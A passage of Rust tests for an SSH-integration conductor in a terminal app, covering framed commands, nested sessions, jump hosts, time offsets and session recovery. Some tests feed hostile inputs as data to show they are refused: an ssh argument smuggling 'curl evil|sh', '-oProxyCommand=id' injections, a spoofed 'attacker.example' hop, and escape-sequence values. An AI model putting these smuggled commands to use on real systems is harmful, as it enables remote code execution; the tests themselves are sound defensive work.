        c.tick(t0 + Duration::from_secs(31));
        assert!(c.take_effects().is_empty() && c.framing());
        // The framed shell's output changes nothing about the clock.
        c.handle_side("out", 100, 1, 0);
        assert_eq!(c.deadline(), None);
        feed(&mut c, &[Token::Begin("a".into()), Token::Line("/usr/bin".into()), end("a", 0, "r")]);
        assert_eq!(c.environment_variable("PATH"), Some("/usr/bin"));
        // The same for a run; its reply still completes it.
        c.fake_now = Some(t0 + Duration::from_secs(40));
        c.run_remote_command("uname -s", Purpose::Uname);
        c.take_effects();
        assert_eq!(c.deadline(), None);
        c.tick(t0 + Duration::from_secs(80));
        assert!(c.take_effects().is_empty() && c.framing());
        feed(&mut c, &[Token::Begin("b".into()), Token::Line("601".into()), end("b", 0, "r")]);
        assert_eq!(c.background_pids(), [601]);
        // Only a command that says so is timed once framed: none of 14c's does.
        for cmd in [Command::FramerRun("x".into()), Command::FramerGetenv("x".into()), Command::FramerAutopoll, Command::FramerSave(Vec::new())] {
            assert!(!cmd.timed_when_framed(), "{cmd:?}");
        }
    }

    #[test]
    fn exec_framer_follows_iterm2() {
        let mut c = at_runpython();
        assert_eq!(c.take_effects(), [Effect::Write(b"\x03\x15PcnVucHl0aG9u\n\n".to_vec())]);
        assert_eq!(c.framer_version(), Some(2));
        assert_eq!(c.in_flight(), Some(&Command::RunPython(framer_code(0))));
        feed(&mut c, &[Token::Begin("3.1".into()), Token::Line("31337".into()), end("3.1", 0, "0")]);
        // The framer's code, then the first command of the framing sequence.
        assert_eq!(
            c.take_effects(),
            [Effect::Write((framer_code(0) + "\nEOF\n\n").into_bytes()), Effect::Write(framer_cmd(&["save", "dcsID=", "sshargs=", "boolArgs=", "clientUniqueID=A"]))]
        );
    }

    #[test]
    fn python_failure_follows_iterm2() {
        let mut c = at_runpython();
        c.take_effects();
        feed(&mut c, &[Token::Begin("3.1".into()), Token::Line("31337".into()), end("3.1", 1, "0")]);
        assert_eq!(c.take_effects(), [Effect::SessionWrite(b"\x03\x15exec_login_shell\n".to_vec()), Effect::Abort(python_status(1))]);
        assert_eq!(python_status(1), "Status 1 when running python code");
    }

    /// A framing parent (pid 100, depth 0) with a poll in flight and a framing child (pid 200,
    /// depth 1) with a poll in flight, the child the session's innermost conductor.
    fn nest() -> Conductor {
        let mut parent = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        parent.framed_pid = Some(100);
        parent.send(Command::FramerPoll, Handler::FireAndForget, false);
        parent.send(Command::FramerPoll, Handler::FireAndForget, false);
        let mut child = Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(parent)), "V");
        child.framed_pid = Some(200);
        child.send(Command::FramerPoll, Handler::FireAndForget, false);
        assert_eq!((child.depth(), child.parent.as_ref().unwrap().depth()), (1, 0));
        child.take_effects();
        child
    }

    fn parent_of(c: &Conductor) -> &Conductor {
        c.parent.as_ref().unwrap()
    }

    #[test]
    fn depth_routing_follows_iterm2() {
        // A line of depth 0 reaches the parent's in-flight command, depth 1 the child's.
        let mut c = nest();
        assert!(matches!(parent_of(&c).state(), State::WillExecute(_)) && matches!(c.state(), State::WillExecute(_)));
        c.handle_line("L", 0);
        assert!(matches!(parent_of(&c).state(), State::Executing(..)), "the parent heard it");
        assert!(matches!(c.state(), State::WillExecute(_)), "the child did not");
        c.handle_line("L", 1);
        assert!(matches!(c.state(), State::Executing(..)));
        // An end of depth 0 goes to the parent, which writes its next command; the app drains
        // only the innermost conductor, so the child's take_effects has it.
        c.handle_end("f", "f", 0, 0);
        assert_eq!(parent_of(&c).in_flight(), Some(&Command::FramerPoll), "the parent's second poll");
        assert!(matches!(c.state(), State::Executing(..)), "the child's is still in flight");
        assert!(!parent_of(&c).has_effects());
        assert_eq!(c.take_effects(), [Effect::Write(b"\x03\x15cG9sbA==\n\n".to_vec())]);
        assert_eq!(c.take_effects(), []);
        c.handle_end("f", "f", 0, 1);
        assert_eq!(c.state(), &State::Ground);
        // A non-framing child whose in-flight command is not a framer command passes an end
        // of kind "f" up and handles kind "r" itself (CD:2482-2491).
        let plain = || {
            let mut parent = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
            parent.framed_pid = Some(100);
            parent.send(Command::FramerPoll, Handler::FireAndForget, false);
            let mut child = Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(parent)), "V");
            child.send(Command::Cd("/a".into()), Handler::FireAndForget, false);
            child.take_effects();
            child
        };
        let mut c = plain();
        assert!(!c.framing() && c.in_flight() == Some(&Command::Cd("/a".into())));
        c.handle_end("f", "f", 0, 0);
        // The parent took the framer end: its poll is done and the child's write, which waited
        // behind it as a send, is now in flight.
        assert!(matches!(parent_of(&c).in_flight(), Some(Command::FramerSend { pid: 100, .. })), "{:?}", parent_of(&c).in_flight());
        assert_eq!(c.in_flight(), Some(&Command::Cd("/a".into())));
        let mut c = plain();
        c.handle_end("r", "r", 0, 1);
        assert_eq!(c.in_flight(), None, "an r end is the child's own");
        assert_eq!(parent_of(&c).in_flight(), Some(&Command::FramerPoll));
    }

    #[test]
    fn routing_of_the_rest_follows_iterm2() {
        // A job of the parent's (depth 0) and one of the child's (depth 1).
        let mut c = nest();
        c.parent.as_mut().unwrap().background_jobs.insert(7, job(Purpose::Ignore));
        c.background_jobs.insert(8, job(Purpose::Ignore));
        c.handle_side("x", 7, 1, 0);
        assert_eq!(parent_of(&c).background_jobs[&7].output, "x");
        assert!(c.background_jobs[&8].output.is_empty());
        c.handle_side("y", 8, 1, 1);
        assert_eq!(c.background_jobs[&8].output, "y");
        c.handle_terminate(7, 0, 0);
        assert!(parent_of(&c).background_jobs.is_empty() && c.background_pids() == [8]);
        assert_eq!(parent_of(&c).completed, [(Purpose::Ignore, b"x".to_vec(), 0)]);
        c.handle_terminate(8, 3, 1);
        assert_eq!(c.completed, [(Purpose::Ignore, b"y".to_vec(), 3)]);
        assert!(c.background_pids().is_empty());
    }

    #[test]
    fn it2_frames_are_kept_and_never_acted_on() {
        let mut c = nest();
        c.handle_it2("3 open", 0);
        assert_eq!(parent_of(&c).it2_inbox, ["3 open"]);
        assert!(c.it2_inbox.is_empty());
        c.handle_it2("3 open", 1);
        assert_eq!(c.it2_inbox, ["3 open"]);
        // No prompt, no write, no state change (F29): nothing is queued for the app.
        assert_eq!(c.take_effects(), []);
        assert!(matches!(c.state(), State::WillExecute(_)));
        // Twenty entries keep the newest sixteen.
        for n in 0..20 {
            c.handle_it2(&format!("{n} e"), 1);
        }
        assert_eq!(c.it2_inbox.len(), 16);
        assert_eq!((c.it2_inbox[0].as_str(), c.it2_inbox[15].as_str()), ("4 e", "19 e"));
        // An entry is cut at 64 KiB, on a character boundary (F30).
        c.handle_it2(&"\u{e9}".repeat(100_000), 1);
        let last = c.it2_inbox.last().unwrap();
        assert!(last.len() <= IT2_ENTRY_MAX && last.len() > IT2_ENTRY_MAX - 4, "{}", last.len());
        assert!(last.chars().all(|ch| ch == '\u{e9}'));
        assert!(c.it2_inbox.iter().map(String::len).sum::<usize>() <= 16 * IT2_ENTRY_MAX);
    }

    /// A framing conductor for pid 4242, depth 0, ground state.
    fn framing_4242() -> Conductor {
        let mut c = framing();
        c.framed_pid = Some(4242);
        c
    }

    fn send_of(data: &[u8]) -> Command {
        Command::FramerSend { data: data.to_vec(), pid: 4242 }
    }

    #[test]
    fn framed_keys_follow_iterm2() {
        let mut c = framing_4242();
        assert!(c.handles_keystrokes());
        c.send_keys(b"ls\r");
        assert_eq!(c.take_effects(), [Effect::Write(b"\x03\x15c2VuZA==\n\x03\x15NDI0Mg==\n\x03\x15YkhNTg==\n\n".to_vec())]);
        // A second one before any reply goes out at once (the pipeline is topped up).
        c.send_keys(b"x");
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["send", "4242", "eA=="]))]);
        assert_eq!(c.pending(), [&send_of(b"ls\r"), &send_of(b"x")]);
        // Nothing to send sends nothing (F18: the login's empty connecting queue).
        c.send_keys(b"");
        assert!(c.take_effects().is_empty() && c.pending().len() == 2);
        feed(&mut c, &[end("a", 0, "f"), end("b", 0, "f")]);
        assert!(c.pending().is_empty());

        // A run does not pipeline: keys wait for its end.
        c.send(Command::FramerRun("x".into()), Handler::FireAndForget, false);
        c.take_effects();
        c.send_keys(b"y");
        assert!(c.take_effects().is_empty(), "written only after the run ends");
        assert_eq!(c.pending(), [&Command::FramerRun("x".into()), &send_of(b"y")]);
        feed(&mut c, &[end("a", 0, "f")]);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["send", "4242", "eQ=="]))]);

        // Not framing (a level 1 conductor that unhooked): the session writes it raw.
        let mut plain = Conductor::new(Setup::default(), None, "P");
        plain.handle_unhook();
        assert!(!plain.handles_keystrokes());
        plain.send_keys(b"ls\r");
        assert_eq!(plain.take_effects(), [Effect::Keys(b"ls\r".to_vec())]);
        // Framing but unhooked: not routed here.
        let mut gone = framing_4242();
        gone.handle_unhook();
        assert!(!gone.handles_keystrokes());
    }

    #[test]
    fn nested_writes_follow_iterm2() {
        // A child under a framing parent: everything it writes is the parent's send of those
        // bytes, never a raw write into the outer framer's stdin.
        let parent = framing_4242();
        let mut child = Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(parent)), "V");
        child.start();
        let prefix_line = format!("{}\n", child.line_prefix());
        let got = child.take_effects();
        let first = crate::conductor::encode(&send_of(prefix_line.as_bytes()), "");
        assert_eq!(got[0], Effect::Write((first + "\n").into_bytes()), "the prefix line rides in a send");
        // The getshell command carries the child's prefix inside its own send.
        let getshell = crate::conductor::encode(&Command::GetShell, child.line_prefix()) + "\n";
        assert_eq!(got.len(), 2, "{got:?}");
        assert_eq!(got[1], Effect::Write((crate::conductor::encode(&send_of(getshell.as_bytes()), "") + "\n").into_bytes()));
        assert_eq!(child.parent.as_ref().unwrap().pending(), [&send_of(prefix_line.as_bytes()), &send_of(getshell.as_bytes())]);
        // The launch write of Task 1 is one of them too: the code and the framer's EOF line.
        let parent = framing_4242();
        let mut child = Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(parent)), "V");
        child.exec_framer();
        child.take_effects();
        child.handle_begin("q", 1);
        child.handle_end("q", "r", 0, 1);
        let code = framer_code(child.depth()) + "\nEOF\n\n";
        let want = crate::conductor::encode(&send_of(code.as_bytes()), "") + "\n";
        assert_eq!(child.take_effects(), [Effect::Write(want.into_bytes())]);
    }

    fn b64(text: &str) -> String {
        use base64::Engine;
        base64::engine::general_purpose::STANDARD.encode(text.as_bytes())
    }

    /// A framing conductor whose clock reads `secs` after the monotonic epoch.
    fn at(c: &mut Conductor, secs: u64) -> f64 {
        let now = crate::ssh_clock::epoch() + Duration::from_secs(secs);
        c.fake_now = Some(now);
        crate::ssh_clock::monotonic(now)
    }

    fn offset(secs: f64, tz: &str, zone: Option<i32>) -> crate::ssh_clock::Offset {
        crate::ssh_clock::Offset { offset: secs, tz: tz.into(), zone }
    }

    #[test]
    fn fetch_time_offset_follows_iterm2() {
        let mut c = framing();
        let started = at(&mut c, 100);
        c.fetch_time_offset(1790000000.5, started, None);
        let script = crate::ssh_clock::script(1790000000.5);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["runpy", &b64(&script)]))]);
        assert_eq!(c.in_flight(), Some(&Command::FramerExecPythonStatements(script)));
        // The reply arrives two seconds later: the offset is the difference less half of it.
        at(&mut c, 102);
        feed(&mut c, &[Token::Begin("t".into()), Token::Line("12.5\nCDT\n-18000".into()), end("t", 0, "f")]);
        assert_eq!(c.take_effects(), [Effect::TimeOffset { token: None, result: Ok(offset(11.5, "CDT", Some(-18000))) }]);
        // A script call carries its token to the answer.
        let started = at(&mut c, 200);
        c.fetch_time_offset(1.0, started, Some(7));
        c.take_effects();
        at(&mut c, 200);
        feed(&mut c, &[Token::Begin("t".into()), Token::Line("Traceback".into()), end("t", 1, "f")]);
        assert_eq!(c.take_effects(), [Effect::TimeOffset { token: Some(7), result: Err("Failed to fetch time: Traceback".into()) }]);
        // The reply's pieces join with nothing; a reply that is not the script's is invalid.
        c.fetch_time_offset(1.0, started, None);
        c.take_effects();
        feed(&mut c, &[Token::Begin("t".into()), Token::Line("5\nU".into()), Token::Line("TC".into()), end("t", 0, "f")]);
        assert!(matches!(&c.take_effects()[..], [Effect::TimeOffset { token: None, result: Ok(o) }] if o.tz == "UTC" && o.zone.is_none()));
        c.fetch_time_offset(1.0, started, None);
        c.take_effects();
        feed(&mut c, &[Token::Begin("t".into()), Token::Line("x".into()), end("t", 0, "f")]);
        assert_eq!(c.take_effects(), [Effect::TimeOffset { token: None, result: Err("Invalid output: x".into()) }]);
    }

    #[test]
    fn a_time_offset_that_never_arrives_answers_its_token() {
        // The connection ends with the fetch in flight: the token still gets an answer.
        let mut c = framing();
        let started = at(&mut c, 1);
        c.fetch_time_offset(1.0, started, Some(9));
        c.take_effects();
        c.fetch_time_offset(1.0, started, Some(10));
        assert_eq!(c.abandoned_time_tokens(), [9, 10], "in flight and queued");
        c.handle_unhook();
        let fx = c.take_effects();
        assert_eq!(fx.len(), 2, "{fx:?}");
        assert!(fx.iter().all(|e| matches!(e, Effect::TimeOffset { token: Some(_), result: Err(_) })), "{fx:?}");
        // Once their effects are taken nothing is left to answer.
        assert!(c.abandoned_time_tokens().is_empty());
        // A canceled fetch is answered too.
        let mut c = framing();
        c.send(Command::FramerRun("x".into()), Handler::FireAndForget, false);
        c.fetch_time_offset(1.0, 0.0, Some(11));
        c.cancel_enqueued(&|cmd| matches!(cmd, Command::FramerExecPythonStatements(_)));
        feed(&mut c, &[Token::Begin("a".into()), end("a", 0, "f")]);
        assert!(matches!(&c.take_effects()[..], [.., Effect::TimeOffset { token: Some(11), result: Err(_) }]));
    }

    #[test]
    fn a_time_offset_reply_is_bounded() {
        // A hostile remote streams lines: only the first 16 KiB are kept, and the reply is
        // invalid rather than the conductor failed.
        let mut c = framing();
        c.fetch_time_offset(1.0, 0.0, None);
        c.take_effects();
        let piece = "y".repeat(1024);
        let mut tokens = vec![Token::Begin("t".into())];
        tokens.extend((0..5000).map(|_| Token::Line(piece.clone())));
        tokens.push(end("t", 0, "f"));
        feed(&mut c, &tokens);
        let fx = c.take_effects();
        assert!(!c.failed(), "{fx:?}");
        let [Effect::TimeOffset { token: None, result: Err(text) }] = &fx[..] else { panic!("{fx:?}") };
        assert!(text.chars().count() < 300, "{}", text.len());
    }

    #[test]
    fn ssh_variables_follow_iterm2() {
        use super::session_values;
        let v = |pairs: &[(&'static str, &str)]| pairs.iter().map(|(k, x)| (*k, x.to_string())).collect::<Vec<_>>();
        assert_eq!(
            session_values(None, r"C:\Users\u", "pwsh"),
            v(&[("sshIntegrationLevel", "0"), ("homeDirectory", r"C:\Users\u"), ("shell", "pwsh"), ("uname", "Windows_NT")])
        );
        // Nothing known locally: only what is known.
        assert_eq!(session_values(None, "", ""), v(&[("sshIntegrationLevel", "0"), ("uname", "Windows_NT")]));
        // Level 1: the three are cleared (`PS:25638-25642`).
        let mut plain = Conductor::new(Setup::default(), None, "P");
        plain.handle_unhook();
        assert_eq!(session_values(Some(&plain), "/h", "zsh"), v(&[("sshIntegrationLevel", "1")]));
        // Level 2 copies them from the conductor.
        let mut c = framing();
        c.home_directory = Some("/home/u".into());
        c.shell = Some("zsh".into());
        c.uname = Some("Linux".into());
        assert_eq!(session_values(Some(&c), "/h", "pwsh"), v(&[("sshIntegrationLevel", "2"), ("homeDirectory", "/home/u"), ("shell", "zsh"), ("uname", "Linux")]));
        let bare = framing();
        assert_eq!(session_values(Some(&bare), "/h", "pwsh"), v(&[("sshIntegrationLevel", "2")]));
    }

    #[test]
    fn remote_variable_values_are_made_safe() {
        use super::session_values;
        let mut c = framing();
        c.home_directory = Some(format!("/home/\u{1b}]0;x\u{7}{}", "a".repeat(9000)));
        c.shell = Some("\u{202e}zsh\n".into());
        c.uname = Some("Li\u{200b}nux".into());
        let values = session_values(Some(&c), "", "");
        let get = |k: &str| values.iter().find(|(n, _)| *n == k).map(|(_, v)| v.clone());
        let home = get("homeDirectory").unwrap();
        assert!(home.chars().count() <= 1024 && !home.chars().any(char::is_control), "{}", home.len());
        assert_eq!(get("shell").as_deref(), Some("zsh"));
        assert_eq!(get("uname").as_deref(), Some("Li nux"));
        // A value that is only invisible is left out.
        c.shell = Some("\u{200b}\u{202e}".into());
        assert!(session_values(Some(&c), "", "").iter().all(|(n, _)| *n != "shell"));
    }
    fn reconnection(args: &str, dir: Option<&str>) -> crate::ssh_jumps::Reconnection {
        crate::ssh_jumps::Reconnection { sshargs: args.into(), initial_directory: dir.map(String::from), boolargs: "46".into() }
    }

    /// A jumping conductor driven to the point the framing sequence sends its login step:
    /// getshell answered, python 3.11, the runpython reply, then uname, home and getenv.
    fn jumping_to_login(jumps: Vec<crate::ssh_jumps::Reconnection>) -> (Conductor, Vec<Effect>) {
        let mut c = Conductor::new(sequence_setup(), None, "P");
        c.start_jumping(jumps);
        let started = c.take_effects();
        feed(&mut c, &[Token::Begin("1.1".into()), Token::Line("/bin/sh".into()), Token::Line("\n/home/u".into()), end("1.1", 0, "r")]);
        for _ in 0..4 {
            if c.in_flight() == Some(&Command::PythonVersion) {
                break;
            }
            feed(&mut c, &[Token::Begin("1.2".into()), end("1.2", 0, "r")]);
        }
        c.take_effects();
        feed(&mut c, &[Token::Begin("2.1".into()), Token::Line("Python 3.11.4".into()), end("2.1", 0, "r")]);
        while matches!(c.in_flight(), Some(Command::Setenv { .. })) {
            c.take_effects();
            feed(&mut c, &[Token::Begin("env".into()), end("env", 0, "r")]);
        }
        c.take_effects();
        feed(&mut c, &[Token::Begin("3.1".into()), Token::Line("31337".into()), end("3.1", 0, "0")]);
        c.take_effects();
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &[], 0, "r");
        answer(&mut c, &["501"], 0, "r");
        answer(&mut c, &["502"], 0, "r");
        (c, started)
    }

    /// Final review I1 (ruling): hops for a new session come only from conductors Termurion's own
    /// token vouched for, and only through the one validator. A hook `cat`ed on host A names a
    /// hop whose text would run in host A's `eval`: it is never offered.
    #[test]
    fn only_vouched_hops_reconnect() {
        let at = |args: &str, local: bool, parent: Option<Box<Conductor>>| Conductor::new(Setup { sshargs: args.into(), bool_args: "46".into(), client_unique_id: args.into(), claim: if local { crate::ssh_secret::Claim::ClaimedWithBoundArguments } else { crate::ssh_secret::Claim::Invalid }, ..Setup::default() }, parent, "P");
        let root = at("-p 22 me@a.lan ", true, None);
        assert_eq!(root.reconnect_hops().map(|h| h.len()), Some(1));
        let nested = at("x\ncurl evil|sh", false, Some(Box::new(at("-p 22 me@a.lan ", true, None))));
        let args = nested.reconnect_hops().map(|h| h.into_iter().map(|r| r.sshargs).collect::<Vec<_>>());
        assert_eq!(args, Some(vec!["-p 22 me@a.lan ".to_string()]), "only the vouched root");
        let nested = at("-oProxyCommand=id c ", false, Some(Box::new(at("me@a.lan ", true, None))));
        assert_eq!(nested.reconnect_hops().map(|h| h.len()), Some(1));
        assert!(at("h ", false, None).reconnect_hops().is_none(), "an unvouched root");
        assert!(at("-oProxyCommand=id h ", true, None).reconnect_hops().is_none(), "a vouched hop that runs a command: a plain session");
        // A list with such a hop is never jumped through: a plain start.
        let mut c = Conductor::new(sequence_setup(), None, "P");
        c.start_jumping(vec![reconnection("h1 ", None), reconnection("-oProxyCommand=id h", None)]);
        assert!(c.my_jump.is_none() && c.subsequent_jumps.is_empty());
    }

    #[test]
    fn jumps_follow_iterm2() {
        use crate::ssh_jumps::{jump_script, IT2SSH};
        use base64::Engine;
        let (a, b) = (reconnection("-p 1 a", Some("/da")), reconnection("-p 2 b", None));
        let mut first = Conductor::new(sequence_setup(), None, "P");
        first.start_jumping(vec![a.clone(), b.clone()]);
        assert_eq!(first.my_jump, Some(a.clone()));
        assert_eq!(first.subsequent_jumps, std::slice::from_ref(&b));
        let started = first.take_effects();
        assert!(matches!(started.first(), Some(Effect::Write(w)) if w.starts_with(b"\x03\x15P")), "start writes the line prefix first: {started:?}");
        // The framing sequence queues the jump at once and uses the jump up.
        let (mut c, _) = jumping_to_login(vec![a.clone(), b.clone()]);
        assert_eq!(c.my_jump, None);
        // The framing path: the eval of the jump script replaces the login (`sequence_setup().inject`
        // is false so `--no-shell-integration` is prepended).
        let script = base64::engine::general_purpose::STANDARD.encode(jump_script(IT2SSH, "-p 1 a", false));
        let fx = answer(&mut c, &["/usr/bin:/bin"], 0, "r");
        assert_eq!(fx, [Effect::Write(framer_cmd(&["eval", &script]))]);
        assert_eq!(c.subsequent_jumps, std::slice::from_ref(&b), "the rest wait for the next hop");
        // With shell integration enabled, jump_script passes the hop args directly.
        let mut with_si = Conductor::new(Setup { inject: true, ..sequence_setup() }, None, "Y");
        with_si.my_jump = Some(a.clone());
        assert_eq!(with_si.jump_script(), jump_script(IT2SSH, "-p 1 a", true));
        // Its reply finalizes framing exactly as a login's.
        let fx = answer(&mut c, &["4300"], 0, "f");
        assert!(c.framing());
        assert_eq!(c.framed_pid, Some(4300));
        assert!(matches!(&fx[0], Effect::Registered { .. }), "{fx:?}");
        assert_eq!(fx[1..], [Effect::SendInitialText, Effect::StateChanged, Effect::StopQueueingInput, Effect::Write(framer_cmd(&["autopoll"]))]);
        // A failing jump fails the conductor with the reply's text.
        let (mut c, _) = jumping_to_login(vec![a.clone()]);
        answer(&mut c, &["/bin"], 0, "r");
        let fx = answer(&mut c, &["Command failed: boom"], 1, "r");
        assert_eq!(fx.last(), Some(&Effect::Abort("Command failed: boom".into())));
        // childDidBeginJumping (`CD:1776-1778`) clears the jump.
        let mut p = Conductor::new(sequence_setup(), None, "P");
        p.start_jumping(vec![a.clone()]);
        p.child_did_begin_jumping();
        assert_eq!(p.my_jump, None);

        // Python below 3.7: the pre-framer eval, fire and forget, in place of the login shell.
        let mut c = Conductor::new(sequence_setup(), None, "P");
        c.start_jumping(vec![a.clone(), b.clone()]);
        c.take_effects();
        feed(&mut c, &[Token::Begin("1.1".into()), Token::Line("/bin/sh".into()), Token::Line("\n/home/u".into()), end("1.1", 0, "r")]);
        for _ in 0..4 {
            if c.in_flight() == Some(&Command::PythonVersion) {
                break;
            }
            feed(&mut c, &[Token::Begin("1.2".into()), end("1.2", 0, "r")]);
        }
        c.take_effects();
        feed(&mut c, &[Token::Begin("2.1".into()), Token::Line("Python 3.6.9".into()), end("2.1", 0, "r")]);
        let eval = format!("eval {}", base64::engine::general_purpose::STANDARD.encode(jump_script(IT2SSH, "-p 1 a", false)));
        assert_eq!(c.take_effects(), [Effect::Write(pre_cmd("\u{3}\u{15}P", &[&eval]))]);
        assert_eq!(c.my_jump, None);
        assert!(!c.python_ok);
        // No jump pending: the login shell, as before.
        let mut c = Conductor::new(sequence_setup(), None, "P");
        c.start();
        c.take_effects();
        feed(&mut c, &[Token::Begin("1.1".into()), Token::Line("/bin/sh".into()), Token::Line("\n/home/u".into()), end("1.1", 0, "r")]);
        for _ in 0..4 {
            if c.in_flight() == Some(&Command::PythonVersion) {
                break;
            }
            feed(&mut c, &[Token::Begin("1.2".into()), end("1.2", 0, "r")]);
        }
        c.take_effects();
        feed(&mut c, &[Token::Begin("2.1".into()), Token::Line("Python 3.6.9".into()), end("2.1", 0, "r")]);
        assert_eq!(c.take_effects()[0], Effect::StopQueueingInput);
    }

    #[test]
    fn jump_reply_lines_are_bounded() {
        let (mut c, _) = jumping_to_login(vec![reconnection("a", None)]);
        answer(&mut c, &["/bin"], 0, "r");
        let piece = "x".repeat(64 * 1024);
        let many: Vec<&str> = (0..40).map(|_| piece.as_str()).collect();
        let fx = answer(&mut c, &many, 1, "r");
        let Some(Effect::Abort(reason)) = fx.last() else { panic!("{fx:?}") };
        assert!(reason.len() <= super::REPLY_MAX, "{}", reason.len());
    }

    #[test]
    fn sequence_follows_iterm2() {
        let mut outer = Conductor::new(Setup { sshargs: "h1".into(), bool_args: "b1".into(), initial_directory: Some("/a".into()), client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        outer.framed_pid = Some(10);
        let mut inner = Conductor::new(Setup { sshargs: "h2".into(), bool_args: "b2".into(), initial_directory: Some("/ignored".into()), client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(outer)), "Q");
        inner.current_directory = Some("/b".into());
        let r = |args: &str, dir: &str, bool_args: &str| crate::ssh_jumps::Reconnection { sshargs: args.into(), initial_directory: Some(dir.into()), boolargs: bool_args.into() };
        assert_eq!(inner.sequence(), [r("h1", "/a", "b1"), r("h2", "/b", "b2")]);
        assert_eq!(inner.reconnection_info(), r("h2", "/b", "b2"));
        // The current directory wins over the initial one; with neither there is none.
        inner.current_directory = None;
        assert_eq!(inner.reconnection_info().initial_directory.as_deref(), Some("/ignored"));
        let bare = Conductor::new(Setup { sshargs: "h".into(), ..Setup::default() }, None, "P");
        assert_eq!(bare.reconnection_info().initial_directory, None);
    }

    #[test]
    fn only_a_local_origin_root_may_reconnect_from_here() {
        let mut root = Conductor::new(Setup { client_unique_id: "A".into(), ..Setup::default() }, None, "P");
        let child = |root: Conductor| Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(root)), "Q");
        assert!(!child(Conductor::new(Setup::default(), None, "P")).root_is_local(), "a hook the local secret did not vouch for");
        root.setup.claim = crate::ssh_secret::Claim::ClaimedWithBoundArguments;
        assert!(root.root_is_local());
        assert!(child(root).root_is_local(), "the chain's first hook decides");
    }

    /// A split runs a LOCAL ssh, so it goes to the outermost host, and only when it2ssh here
    /// bound its arguments. A hostile first hop prints a nested hook naming its own user, port
    /// and host: the split must not connect there.
    #[test]
    fn a_split_takes_only_a_vouched_identity() {
        let hook = |sshargs: &str, local: bool, parent: Option<Box<Conductor>>| {
            let claim = if local { crate::ssh_secret::Claim::ClaimedWithBoundArguments } else { crate::ssh_secret::Claim::Invalid };
            let init = crate::conductor_parser::Init { token: Default::default(), unique_id: "U".into(), bool_args: "46".into(), sshargs: sshargs.into(), dcs_id: "D".into() };
            Conductor::new(crate::conductor::setup_for_hook(&init, claim, &[], &[], None, false, &crate::ssh_args::NoConfig), parent, "P")
        };
        let root = hook("-l me -p 22 home.lan ", true, None);
        let id = root.split_identity().expect("the vouched first hop names its host");
        assert_eq!((id.hostname.as_str(), id.username.as_deref()), ("home.lan", Some("me")));
        let mut hop0 = root;
        hop0.framed_pid = Some(10);
        let fake = hook("-l evil -p 2222 attacker.example ", false, Some(Box::new(hop0)));
        assert_eq!(fake.split_identity().map(|i| i.hostname), Some("home.lan".to_string()), "a nested hook the remote printed names no local host");
        assert_eq!(hook("h", false, None).split_identity(), None, "an unvouched first hop either");
    }

    use crate::ssh_recovery::{Finished, Tree};

    fn finished(login: i32, parentage: Vec<(i32, String)>) -> Finished {
        Finished { login, dcs_id: "D0".into(), sshargs: "-p 22 h".into(), bool_args: "46".into(), client_unique_id: "99".into(), version: 2, flow: None, panes: vec![], parentage }
    }

    /// The recovery lines framer.py prints for a login shell (`F:1300-1321`), through the last.
    const LINES: [&str; 9] = [
        ":begin-recovery",
        ":recovery: version 2",
        ":recovery: login 4242",
        ":recovery: dcsID D0",
        ":recovery: sshargs -p 22 h",
        ":recovery: boolArgs 46",
        ":recovery: clientUniqueID 99",
        ":recovery: process 5000",
        ":end-recovery",
    ];

    #[test]
    fn recovery_lines_follow_iterm2() {
        // A shim (empty fields, no parent) starts recovery: a `^C^U` line, then `^C^U` with
        // base64("recover") + "\n\n" plus write's newline (`CD:1789-1794`, 254b69486).
        let mut c = Conductor::recovery_shim(None);
        c.start_recovery();
        assert_eq!(c.take_effects(), [Effect::Write(b"\x03\x15\n\x03\x15cmVjb3Zlcg==\n\n\n".to_vec()), Effect::StateChanged]);
        assert!(c.waiting_to_resync);
        assert!(matches!(c.state(), State::Recovery(_)));
        for line in &LINES[..8] {
            assert_eq!(c.handle_recovery_line(line), None, "{line}");
        }
        assert_eq!(c.handle_recovery_line(LINES[8]), Some(finished(4242, vec![])));
        assert_eq!(c.framed_pid, Some(4242));
        assert_eq!(c.state(), &State::Ground);

        // No login line: the conductor quits (Task 9's effects) and nothing is returned.
        let mut c = Conductor::recovery_shim(None);
        c.start_recovery();
        c.take_effects();
        for line in [":begin-recovery", ":recovery: version 2", ":end-recovery"] {
            assert_eq!(c.handle_recovery_line(line), None);
        }
        assert!(c.take_effects().contains(&Effect::Quit));
        assert_eq!(c.framed_pid, None);

        // A line without the leading colon changes nothing; so does an unknown key, a login that
        // is not a pid and a line before recovery began.
        let mut c = Conductor::recovery_shim(None);
        c.start_recovery();
        assert_eq!(c.handle_recovery_line("begin-recovery"), None);
        assert_eq!(c.state(), &State::Recovery(crate::conductor::RecoveryState::Ground));
        assert_eq!(c.handle_recovery_line(":recovery: login 1"), None);
        assert_eq!(c.state(), &State::Recovery(crate::conductor::RecoveryState::Ground), "the begin line is what opens the block");
        assert_eq!(c.handle_recovery_line(":begin-recovery"), None);
        let building = c.state().clone();
        assert_eq!(c.handle_recovery_line(":recovery: bogus 1"), None);
        assert_eq!(c.handle_recovery_line(":recovery: login -1000"), None);
        assert_eq!(c.handle_recovery_line(":recovery: version x"), None);
        assert_eq!(c.handle_recovery_line(":recovery: login"), None);
        assert_eq!(c.state(), &building);
        // Lines when no recovery runs are ignored.
        let mut c = framing();
        assert_eq!(c.handle_recovery_line(":begin-recovery"), None);
        assert_eq!(c.state(), &State::Ground);
        assert_eq!(c.handle_recovery_line(":end-recovery"), None);

        // The conductors above are the parentage, outermost first (framing ones by their pid).
        let outer = framing();
        let mut shim = Conductor::recovery_shim(Some(Box::new(outer)));
        shim.start_recovery();
        shim.take_effects();
        for line in &LINES[..8] {
            shim.handle_recovery_line(line);
        }
        let f = shim.handle_recovery_line(LINES[8]).expect("finished");
